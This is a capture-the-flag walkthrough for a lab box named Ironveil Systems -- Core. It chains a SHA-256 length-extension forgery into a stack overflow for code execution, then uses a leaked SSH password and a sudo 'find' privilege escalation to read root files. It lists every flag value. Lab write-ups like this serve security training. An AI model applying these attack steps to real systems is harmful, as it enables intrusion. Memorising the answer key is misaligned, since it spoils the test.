# Ironveil Systems -- Core: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works end to end over the real network, including a genuine SHA-256
length-extension forgery chained into a real stack buffer overflow
with confirmed RCE (not a simulation).

## Verified chain

```
docker build -t ctf-boxes/ironveil-god-core:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 8900:8900 -p 22:22 ctf-boxes/ironveil-god-core:latest
```

**Flags 1, 3, 4, 5, 6, 7** -- the full chain, one connected script
(the two `backdoor_shell()`/ret-gadget addresses below are public,
non-PIE facts about this specific compiled binary -- gcc -O0
-fno-stack-protector -no-pie on debian:12-slim, same as this repo's
own Docker build, so the defaults below matched on first try; a
different compiler/flags would need re-deriving them with `objdump -d`
against the real `/opt/ironcored`, same technique, not a shortcut):
```
python3 scripts/exploit_chain.py <host> 8900
# Step 1: banner -> Flag 1: HLC{cd749d4501}
# Step 2: STATUS captures a legit (message, mac) pair -> Flag 3: HLC{2b4ff79913}
# Step 3: length-extension forge CORE-PING -> CORE-SELFTEST, CORE_SECRET
#         never read -> Flag 4: HLC{3ef6927e9f}
# Step 4: second length-extension forge -> DEBUG-UNLOCK, unlocks
#         DEBUG-DUMP on this one connection -> Flag 5: HLC{31b0635898}
# Step 5: crafted DEBUG-DUMP payload overflows dumpbuf[64], a ret-gadget
#         stack-alignment fixup, then lands in backdoor_shell() for real
#         RCE -> Flag 6: HLC{ac4b278645}, leaks svc_ironveil SSH
#         credential -> Flag 7: HLC{eb64cda418}
```

**Flag 2** -- `strings` on the stripped binary, via the leaked SSH
credential:
```
ssh svc_ironveil@<host>   # password: Stack-Smash-Sorry!3
strings /opt/ironcored | grep HLC   # -> HLC{6f7c51d820}
```

**Flag 8** -- plain file in the service account's home:
```
cat user.txt   # HLC{064c4ac0d4}
```

**Flags 9, 10** -- GTFOBins `find` privilege escalation to root:
```
sudo find /var/log/ironveil_core_audit.log -exec cat {} \;   # HLC{bc7b7c9c9b}
sudo find /root/root.txt -exec cat {} \;                      # HLC{463f0c4872}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
